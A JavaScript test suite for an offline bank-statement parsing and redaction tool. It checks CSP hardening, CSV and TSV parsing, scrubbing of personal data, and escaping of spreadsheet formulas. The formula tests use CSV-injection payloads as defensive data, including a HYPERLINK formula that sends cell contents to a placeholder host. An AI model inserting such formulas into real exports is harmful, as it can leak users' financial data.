import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { webcrypto } from "node:crypto";
import { readFileSync } from "node:fs";
import test from "node:test";
import { fileURLToPath } from "node:url";
import vm from "node:vm";

const scriptPath = fileURLToPath(new URL("../scripts/open-ledger-lens.sh", import.meta.url));
const htmlPath = fileURLToPath(new URL("../tools/ledger-lens/index.html", import.meta.url));

function extractAllInlineScripts(html) {
  const scripts = [];
  const lower = html.toLowerCase();
  let pos = 0;
  while (true) {
    const start = lower.indexOf("<script", pos);
    if (start === -1) break;
    const openEnd = html.indexOf(">", start);
    assert.notEqual(openEnd, -1, "unclosed <script> tag");
    const closeStart = lower.indexOf("</script>", openEnd + 1);
    assert.notEqual(closeStart, -1, "missing </script> tag");
    scripts.push(html.slice(openEnd + 1, closeStart));
    pos = closeStart + "</script>".length;
  }
  assert.ok(scripts.length > 0, "index.html must contain an inline script");
  return scripts;
}

function loadHelpers() {
  const html = readFileSync(htmlPath, "utf8");
  const inline = extractAllInlineScripts(html)[0];
  const src = [
    inline.slice(inline.indexOf("const PII_PATTERNS"), inline.indexOf("const state")),
    inline.slice(inline.indexOf("function parseDelimited("), inline.indexOf("function fmtMoney(")),
    "({ parseDelimited, csvEscape, createAliasMap, randomJitterFactor, buildCleanCSV, detectDateOrder, detectCurrency, parseDate, toISODate, parseAmount, detectColumns, scrubText })",
  ].join("\n");
  return vm.runInNewContext(src, { crypto: webcrypto, Uint32Array, Map, Set, Date, Math, String, RegExp, Error, parseFloat, isNaN });
}

test("open-ledger-lens.sh --check verifies index.html without opening a browser", () => {
  const res = spawnSync(scriptPath, ["--check"], { encoding: "utf8" });
  assert.equal(res.status, 0, res.stderr);
});

test("Ledger Lens HTML is offline with hardened CSP, no external/protocol-relative URLs, no unsafe HTML sinks, and valid JS", () => {
  const html = readFileSync(htmlPath, "utf8");
  assert.match(html, /Content-Security-Policy[^>]*default-src 'none'/);
  assert.match(html, /Content-Security-Policy[^>]*connect-src 'none'/);
  assert.match(html, /Content-Security-Policy[^>]*base-uri 'none'/);
  assert.match(html, /Content-Security-Policy[^>]*form-action 'none'/);

  const urls = (html.match(/https?:\/\/[^\s"'<>]+/g) || []).filter((u) => u !== "http://www.w3.org/2000/svg");
  assert.deepEqual(urls, []);
  assert.equal(/(?:src|href|action)\s*=\s*["']\/\//i.test(html), false, "no protocol-relative external URLs");

  const scripts = extractAllInlineScripts(html);
  for (const code of scripts) {
    for (const sink of ["innerHTML", "outerHTML", "insertAdjacentHTML", "document.write"]) {
      assert.equal(code.includes(sink), false, `inline script must not use ${sink}`);
    }
    assert.doesNotThrow(() => new vm.Script(code));
  }
});

test("parses bank preamble, split Debit/Credit columns, DMY dates, and EUR currency", () => {
  const api = loadHelpers();
  const csv = [
    "Account Export",
    "Statement Period: Jan 2025 - Feb 2025",
    "",
    "Date,Description,Debit,Credit,Category",
    '25/01/2025,"Corner Bakery","€12,50","",Dining',
    '01/02/2025,"Client Deposit","","€2.400,00",Income',
  ].join("\n");
  const parsed = api.parseDelimited(csv);
  assert.equal(parsed.skippedPreamble, 2);
  const cols = api.detectColumns(parsed.headers);
  assert.equal(cols.date, 0);
  assert.equal(cols.amount, -1);
  assert.equal(cols.debit, 2);
  assert.equal(cols.credit, 3);
  assert.equal(api.detectDateOrder(parsed.data, cols.date), "DMY");
  assert.equal(api.detectCurrency(parsed.data, [cols.debit, cols.credit]), "€");
  assert.equal(api.toISODate(api.parseDate(parsed.data[0][cols.date], "DMY")), "2025-01-25");
  assert.equal(api.parseAmount(parsed.data[0][cols.debit]), 12.5);
  assert.equal(api.parseAmount(parsed.data[1][cols.credit]), 2400);
});

test("neutralizes CSV formulas in text fields while preserving numeric amounts", () => {
  const api = loadHelpers();
  assert.equal(api.csvEscape('=HYPERLINK("http://x/?"&A1,"c")'), `"'=HYPERLINK(""http://x/?""&A1,""c"")"`);
  assert.equal(api.csvEscape("+1+1"), "'+1+1");
  assert.equal(api.csvEscape("-cmd"), "'-cmd");
  assert.equal(api.csvEscape("@SUM(A1:A2)"), "'@SUM(A1:A2)");
  assert.equal(api.csvEscape("\tleading-tab"), "'\tleading-tab");
  assert.equal(api.csvEscape("-12.50", true), "-12.50");
});

test("parses accounting negatives, DR/CR markers, TSV, and redacts PII patterns", () => {
  const api = loadHelpers();
  assert.equal(api.parseAmount("($18.50)"), -18.5);
  assert.equal(api.parseAmount("45.20 DR"), -45.2);
  assert.equal(api.parseAmount("100.00 CR"), 100);

  const tsv = "Transaction Date\tPayee\tAmount\n2025-11-04\tGrocery Co\t-54.22";
  const tsvCols = api.detectColumns(api.parseDelimited(tsv).headers);
  assert.deepEqual({ date: tsvCols.date, title: tsvCols.title, amount: tsvCols.amount }, { date: 0, title: 1, amount: 2 });

  const scrubbed = api.scrubText(
    "SSN 000-00-0000 EIN 12-3456789 acct 1234-5678-9012-3456 card ending 4821 ref #9876 mail user@example.invalid phone 555-010-1234 Zelle to Jane Doe"
  );
  assert.equal(
    scrubbed,
    "SSN [SSN] EIN [EIN] acct [NUM] card ending [TAIL] ref #[ID] mail [EMAIL] phone [PHONE] Zelle to [PERSON]"
  );
});

test("buildCleanCSV scrubs categories, neutralizes formulas, uses fixed filenames, and uses random dummy aliases/jitter", () => {
  const api = loadHelpers();
  const mapping = { date: 0, title: 1, amount: 2, category: 3, account: 4 };
  const rows = [
    { iso: "2025-05-01", title: '=HYPERLINK("x","y")', cashSigned: -100, category: "mail user@example.invalid", account: "Checking ending 4821" },
    { iso: "2025-05-02", title: "Corner Cafe", cashSigned: -50, category: "Dining", account: "Checking ending 4821" },
  ];

  const redacted = api.buildCleanCSV(rows, "scrub", mapping);
  assert.equal(redacted.filename, "ledger-export.redacted.csv");
  assert.ok(redacted.csv.includes(`"'=HYPERLINK(""x"",""y"")"`));
  assert.ok(redacted.csv.includes("mail [EMAIL]"));
  assert.ok(redacted.csv.includes("Checking ending [TAIL]"));
  assert.ok(redacted.csv.includes(",-100.00,"));

  const trend = api.buildCleanCSV(rows, "trend", mapping);
  assert.equal(trend.filename, "ledger-export.no-descriptions.csv");
  assert.equal(trend.csv.includes("Corner Cafe"), false);
  assert.ok(trend.csv.includes("mail [EMAIL]"));

  const dummy1 = api.buildCleanCSV(rows, "dummy", mapping);
  const dummy2 = api.buildCleanCSV(rows, "dummy", mapping);
  assert.equal(dummy1.filename, "ledger-export.dummy.csv");
  assert.ok(dummy1.csv.includes("Payee_001"));
  assert.ok(dummy1.csv.includes("Payee_002"));
  assert.ok(dummy1.csv.includes("Cat_01"));
  assert.ok(dummy1.csv.includes("Acct_01"));
  assert.equal(dummy1.csv.includes("Corner Cafe"), false);
  assert.equal(dummy1.csv.includes("4821"), false);
  assert.notEqual(dummy1.csv, dummy2.csv, "dummy jitter should vary per export");
});
